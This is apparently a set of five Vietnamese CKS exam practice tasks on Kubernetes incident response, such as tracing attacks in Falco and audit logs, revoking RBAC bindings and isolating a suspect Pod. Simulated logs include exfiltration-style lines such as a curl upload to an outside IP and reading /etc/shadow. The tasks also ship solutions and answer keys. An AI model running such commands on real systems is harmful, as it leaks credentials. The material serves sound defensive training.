@@@ cks-rt-attack-01
comp: rt-attack
level: 1
minutes: 5
title: Dựng lại chuỗi tấn công từ nhật ký cảnh báo Falco
context: tệp `/opt/course/13/falco.log`
docs: The Falco Project | https://falco.org/docs/
refs: cks-study-guide
@@task
Tệp `/opt/course/13/falco.log` chứa cảnh báo Falco đã gom từ nhiều node, chưa sắp theo thời gian. Mỗi dòng có dạng `thời gian|namespace/pod|rule|command`.

Chỉ một Pod cho thấy đủ chuỗi: mở shell, đọc tệp nhạy cảm, rồi kết nối ra ngoài.

1. Ghi `namespace/pod` đó vào `/opt/course/13/pod.txt`.
2. Ghi toàn bộ dòng cảnh báo của Pod đó, sắp theo thời gian tăng dần, vào `/opt/course/13/timeline.txt`.
@@setup
```bash
sudo mkdir -p /opt/course/13 && sudo chown "$USER" /opt/course/13
cat > /opt/course/13/falco.log <<'LOG'
10:14:52|shop/cart-7d9|Outbound connection|curl -T /tmp/s.txt http://203.0.113.9
10:02:11|shop/search-5c4|Terminal shell in container|sh
10:11:03|shop/cart-7d9|Terminal shell in container|bash
10:05:40|infra/backup-0|Read sensitive file|cat /etc/shadow
10:13:27|shop/cart-7d9|Read sensitive file|cat /etc/shadow
10:20:18|infra/backup-0|Outbound connection|curl https://backup.example.com
10:09:55|shop/search-5c4|Outbound connection|wget http://pkg.example.com
LOG
```
@@solution
Đếm số loại rule khác nhau theo từng Pod; Pod đạt ba loại là ứng viên.

```bash
cd /opt/course/13
awk -F'|' '{print $2"|"$3}' falco.log | sort -u | cut -d'|' -f1 | uniq -c
```

`shop/cart-7d9` là Pod duy nhất có ba loại. Trường thời gian `HH:MM:SS` sắp được bằng sắp chuỗi.

```bash
echo shop/cart-7d9 > pod.txt
grep -F '|shop/cart-7d9|' falco.log | sort > timeline.txt
```
@@check
```bash
cat /opt/course/13/pod.txt        # shop/cart-7d9
cat /opt/course/13/timeline.txt   # 3 dòng: 10:11:03 shell, 10:13:27 đọc shadow, 10:14:52 kết nối ra ngoài
```
@@traps
- Chọn Pod theo một cảnh báo nghiêm trọng đơn lẻ: `infra/backup-0` cũng đọc `/etc/shadow` nhưng không có bước mở shell.

@@@ cks-rt-attack-02
comp: rt-attack
level: 2
minutes: 8
title: Tìm danh tính đã đọc Secret từ audit log và thu hồi quyền
context: namespace `vault-app`, tệp `/opt/course/14/audit.log`
docs: Auditing | https://kubernetes.io/docs/tasks/debug/debug-cluster/audit/
docs: Using RBAC Authorization | https://kubernetes.io/docs/reference/access-authn-authz/rbac/
refs: cks-cheat-sheet
@@task
Secret `db-root` trong namespace `vault-app` nghi đã bị lộ. Tệp `/opt/course/14/audit.log` là bản sao audit log, mỗi dòng một sự kiện JSON.

1. Tìm ServiceAccount đã đọc thành công Secret này. Ghi vào `/opt/course/14/actor.txt` một dòng dạng `<username đầy đủ>,<IP nguồn>`.
2. Xoá RoleBinding trong `vault-app` đang cấp quyền đọc Secret cho ServiceAccount đó. Không xoá ServiceAccount và không đụng tới binding khác.
@@setup
```bash
kubectl create namespace vault-app
kubectl -n vault-app create secret generic db-root --from-literal=password=s3cr3t
for s in api metrics-reader; do kubectl -n vault-app create serviceaccount $s; done
kubectl -n vault-app create role secret-get --verb=get --resource=secrets
kubectl -n vault-app create role pod-view --verb=get,list --resource=pods
kubectl -n vault-app create rolebinding debug-tmp --role=secret-get --serviceaccount=vault-app:metrics-reader
kubectl -n vault-app create rolebinding metrics-pods --role=pod-view --serviceaccount=vault-app:metrics-reader
sudo mkdir -p /opt/course/14 && sudo chown "$USER" /opt/course/14
ev() { printf '{"kind":"Event","apiVersion":"audit.k8s.io/v1","stage":"ResponseComplete","requestReceivedTimestamp":"%s","user":{"username":"system:serviceaccount:vault-app:%s"},"sourceIPs":["%s"],"verb":"%s","objectRef":{"resource":"%s","namespace":"vault-app","name":"%s"},"responseStatus":{"code":%s}}\n' "$@"; }
{
ev 2026-03-02T08:00:01Z api 10.0.1.5 get configmaps app-config 200
ev 2026-03-02T08:03:10Z api 10.0.1.5 get secrets db-root 403
ev 2026-03-02T08:07:44Z metrics-reader 10.0.2.77 list pods "" 200
ev 2026-03-02T08:08:02Z metrics-reader 10.0.2.77 get secrets db-root 200
} > /opt/course/14/audit.log
```
@@solution
Lọc đúng resource, tên, verb và mã trả về 200 để loại các lần bị từ chối.

```bash
jq -r 'select(.objectRef.resource=="secrets" and .objectRef.name=="db-root" and .responseStatus.code==200)
  | "\(.user.username),\(.sourceIPs[0])"' /opt/course/14/audit.log | sort -u | tee /opt/course/14/actor.txt
```

Kết quả là `metrics-reader`. Liệt kê binding kèm role và subject để chọn đúng cái cấp quyền Secret.

```bash
kubectl -n vault-app get rolebindings -o wide
kubectl -n vault-app describe role secret-get
kubectl -n vault-app delete rolebinding debug-tmp
```
@@check
```bash
cat /opt/course/14/actor.txt   # system:serviceaccount:vault-app:metrics-reader,10.0.2.77
kubectl auth can-i get secrets -n vault-app --as=system:serviceaccount:vault-app:metrics-reader   # no
kubectl auth can-i list pods -n vault-app --as=system:serviceaccount:vault-app:metrics-reader     # yes
```
@@traps
- Không lọc `responseStatus.code` thì `api` cũng xuất hiện, dù yêu cầu của nó đã bị từ chối với 403.
- Xoá `metrics-pods` thay vì `debug-tmp` làm mất quyền hợp lệ mà quyền đọc Secret vẫn còn.

@@@ cks-rt-attack-03
comp: rt-attack
level: 3
minutes: 12
title: Lần theo hành vi của token bị đánh cắp và gỡ cơ chế bám trụ
context: namespace `build-farm`, tệp `/opt/course/15/audit.log`
docs: Auditing | https://kubernetes.io/docs/tasks/debug/debug-cluster/audit/
docs: Using RBAC Authorization | https://kubernetes.io/docs/reference/access-authn-authz/rbac/
refs: cks-study-guide, cks-cheat-sheet
@@task
Token của một ServiceAccount trong `build-farm` bị dùng từ địa chỉ ngoài dải nội bộ `10.0.0.0/8`. Audit log nằm ở `/opt/course/15/audit.log`.

1. Ghi username bị lợi dụng vào `/opt/course/15/actor.txt`.
2. Ghi mọi yêu cầu thành công từ địa chỉ bên ngoài vào `/opt/course/15/timeline.txt`, theo thời gian, mỗi dòng dạng `<timestamp> <verb> <resource> <name>`.
3. Kẻ tấn công đã tạo một đường quay lại với quyền cao. Gỡ toàn bộ các đối tượng nó đã tạo cho mục đích này, và xoá ClusterRoleBinding đang cấp `cluster-admin` cho chính ServiceAccount bị lợi dụng.
@@setup
```bash
kubectl create namespace build-farm
kubectl -n build-farm create serviceaccount runner
kubectl create clusterrolebinding runner-ci --clusterrole=cluster-admin --serviceaccount=build-farm:runner
kubectl -n build-farm create serviceaccount node-helper
kubectl create clusterrolebinding node-helper-admin --clusterrole=cluster-admin --serviceaccount=build-farm:node-helper
sudo mkdir -p /opt/course/15 && sudo chown "$USER" /opt/course/15
ev() { printf '{"kind":"Event","apiVersion":"audit.k8s.io/v1","stage":"ResponseComplete","requestReceivedTimestamp":"%s","user":{"username":"system:serviceaccount:build-farm:runner"},"sourceIPs":["%s"],"verb":"%s","objectRef":{"resource":"%s","name":"%s"},"responseStatus":{"code":%s}}\n' "$@"; }
{
ev 2026-04-11T01:00:00Z 10.0.3.4 get pods build-1 200
ev 2026-04-11T02:16:30Z 198.51.100.23 create serviceaccounts node-helper 201
ev 2026-04-11T02:14:05Z 198.51.100.23 get secrets prod-db 404
ev 2026-04-11T02:17:12Z 198.51.100.23 create clusterrolebindings node-helper-admin 201
ev 2026-04-11T02:15:20Z 198.51.100.23 list pods "" 200
} > /opt/course/15/audit.log
```
@@solution
Lọc theo IP không bắt đầu bằng `10.` để thấy ai và làm gì; loại yêu cầu lỗi bằng mã nhỏ hơn 300.

```bash
cd /opt/course/15
jq -r 'select(.sourceIPs[0] | startswith("10.") | not) | .user.username' audit.log | sort -u | tee actor.txt
jq -r 'select((.sourceIPs[0] | startswith("10.") | not) and .responseStatus.code < 300)
  | "\(.requestReceivedTimestamp) \(.verb) \(.objectRef.resource) \(.objectRef.name)"' audit.log | sort | tee timeline.txt
```

Dòng thời gian cho thấy ServiceAccount `node-helper` được tạo rồi được gắn `cluster-admin`. Kiểm lại trên cluster trước khi xoá.

```bash
kubectl get clusterrolebinding node-helper-admin -o wide
kubectl delete clusterrolebinding node-helper-admin
kubectl -n build-farm delete serviceaccount node-helper
kubectl get clusterrolebindings -o wide | grep 'build-farm/runner'
kubectl delete clusterrolebinding runner-ci
```
@@check
```bash
cat /opt/course/15/actor.txt      # system:serviceaccount:build-farm:runner
cat /opt/course/15/timeline.txt   # 3 dòng: list pods, create serviceaccounts, create clusterrolebindings
kubectl get clusterrolebinding node-helper-admin        # NotFound
kubectl -n build-farm get sa node-helper                # NotFound
kubectl auth can-i create clusterrolebindings --as=system:serviceaccount:build-farm:runner   # no
```
@@traps
- ClusterRoleBinding không thuộc namespace nào: xoá ServiceAccount mà bỏ binding lại thì chỉ cần tạo lại đúng tên là có lại `cluster-admin`.
- File log không theo thứ tự thời gian; chép nguyên thứ tự sẽ ra timeline sai.

@@@ cks-rt-attack-04
comp: rt-attack
level: 2
minutes: 8
title: Giữ bằng chứng và cô lập một Pod nghi bị xâm nhập
context: namespace `checkout-x`
docs: Network Policies | https://kubernetes.io/docs/concepts/services-networking/network-policies/
docs: Debug Running Pods | https://kubernetes.io/docs/tasks/debug/debug-application/debug-running-pod/
refs: cks-study-guide
@@task
Deployment `payment-page` trong namespace `checkout-x` chạy 1 replica phía sau Service `payment-page`. Pod hiện tại bị nghi đã bị xâm nhập và cần được điều tra tiếp.

1. Lưu manifest hiện tại của Pod vào `/opt/course/16/pod.yaml` và log của nó vào `/opt/course/16/pod.log`.
2. Không xoá Pod. Tách Pod khỏi Service và khỏi Deployment bằng cách đổi label `app` của nó thành `forensics`, để một Pod mới thay thế.
3. Tạo NetworkPolicy `isolate-forensics` chặn mọi ingress và egress của Pod có `app=forensics`.
@@setup
```bash
kubectl create namespace checkout-x
kubectl -n checkout-x create deployment payment-page --image=nginx:1.27
kubectl -n checkout-x expose deployment payment-page --port=80
kubectl -n checkout-x rollout status deployment payment-page
sudo mkdir -p /opt/course/16 && sudo chown "$USER" /opt/course/16
```
@@solution
Thu bằng chứng trước khi thay đổi bất cứ gì. Giữ tên Pod trong biến vì sau khi đổi label sẽ có hai Pod.

```bash
POD=$(kubectl -n checkout-x get pods -l app=payment-page -o jsonpath='{.items[0].metadata.name}')
kubectl -n checkout-x get pod "$POD" -o yaml > /opt/course/16/pod.yaml
kubectl -n checkout-x logs "$POD" > /opt/course/16/pod.log
```

Áp policy trước rồi mới đổi label, để Pod bị cô lập ngay khi mang label mới.

```bash
kubectl apply -f - <<'YAML'
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: isolate-forensics
  namespace: checkout-x
spec:
  podSelector:
    matchLabels:
      app: forensics
  policyTypes: ["Ingress", "Egress"]
YAML
kubectl -n checkout-x label pod "$POD" app=forensics --overwrite
```
@@check
```bash
kubectl -n checkout-x get pods --show-labels   # Pod cũ app=forensics và một Pod mới app=payment-page
kubectl -n checkout-x get endpointslices -l kubernetes.io/service-name=payment-page -o wide   # chỉ có IP của Pod mới
kubectl -n checkout-x describe networkpolicy isolate-forensics   # không cho phép ingress, egress
ls -s /opt/course/16                            # pod.yaml và pod.log
```
@@traps
- Scale Deployment về 0 hoặc xoá Pod làm mất tiến trình và filesystem đang cần điều tra.
- Chỉ thêm label mới mà giữ `app=payment-page` thì Pod vẫn nhận lưu lượng từ Service.

@@@ cks-rt-attack-05
comp: rt-attack
level: 2
minutes: 8
title: Pod lạ cứ xuất hiện lại sau khi bị xoá
context: namespace `hr-portal`
docs: CronJob | https://kubernetes.io/docs/concepts/workloads/controllers/cron-jobs/
docs: Owners and Dependents | https://kubernetes.io/docs/concepts/overview/working-with-objects/owners-dependents/
refs: cks-study-guide
@@task
Trong namespace `hr-portal` thỉnh thoảng xuất hiện các Pod không thuộc ứng dụng nào của đội. Xoá đi thì ít phút sau lại có.

1. Lần theo chủ sở hữu để tìm đối tượng gốc sinh ra chúng. Ghi vào `/opt/course/17/source.txt` một dòng dạng `<kind>/<tên>,<serviceAccountName mà Pod dùng>`.
2. Ghi manifest của đối tượng gốc vào `/opt/course/17/source.yaml`.
3. Xoá đối tượng gốc cùng các Job và Pod nó đã tạo. Không đụng tới ứng dụng `portal`.
@@setup
```bash
kubectl create namespace hr-portal
kubectl -n hr-portal create deployment portal --image=nginx:1.27
kubectl -n hr-portal create serviceaccount log-agent
kubectl apply -f - <<'YAML'
apiVersion: batch/v1
kind: CronJob
metadata:
  name: log-rotate
  namespace: hr-portal
spec:
  schedule: "*/2 * * * *"
  jobTemplate:
    spec:
      template:
        spec:
          serviceAccountName: log-agent
          restartPolicy: Never
          containers:
            - name: rotate
              image: busybox:1.36
              command: ["sh", "-c", "sleep 600"]
YAML
kubectl -n hr-portal create job log-rotate-now --from=cronjob/log-rotate
sudo mkdir -p /opt/course/17 && sudo chown "$USER" /opt/course/17
```
@@solution
Đi ngược `ownerReferences`: Pod thuộc Job, Job thuộc CronJob.

```bash
kubectl -n hr-portal get pods -o custom-columns='POD:.metadata.name,OWNER:.metadata.ownerReferences[0].kind,NAME:.metadata.ownerReferences[0].name,SA:.spec.serviceAccountName'
kubectl -n hr-portal get jobs -o custom-columns='JOB:.metadata.name,OWNER:.metadata.ownerReferences[0].kind,NAME:.metadata.ownerReferences[0].name'
```

Gốc là CronJob `log-rotate`. Lưu bằng chứng rồi xoá; Job và Pod thuộc nó được dọn theo owner reference.

```bash
echo "CronJob/log-rotate,log-agent" > /opt/course/17/source.txt
kubectl -n hr-portal get cronjob log-rotate -o yaml > /opt/course/17/source.yaml
kubectl -n hr-portal delete cronjob log-rotate
```
@@check
```bash
cat /opt/course/17/source.txt                # CronJob/log-rotate,log-agent
grep -c 'kind: CronJob' /opt/course/17/source.yaml   # ít nhất 1
kubectl -n hr-portal get cronjobs,jobs       # No resources found
kubectl -n hr-portal get pods                # sau ít giây chỉ còn Pod của portal
```
@@traps
- Dừng ở Job và chỉ xoá Job thì CronJob tạo Job mới ở lịch kế tiếp.
- Xoá CronJob trước khi lưu manifest làm mất bằng chứng về command và ServiceAccount mà kẻ tấn công đã dùng.
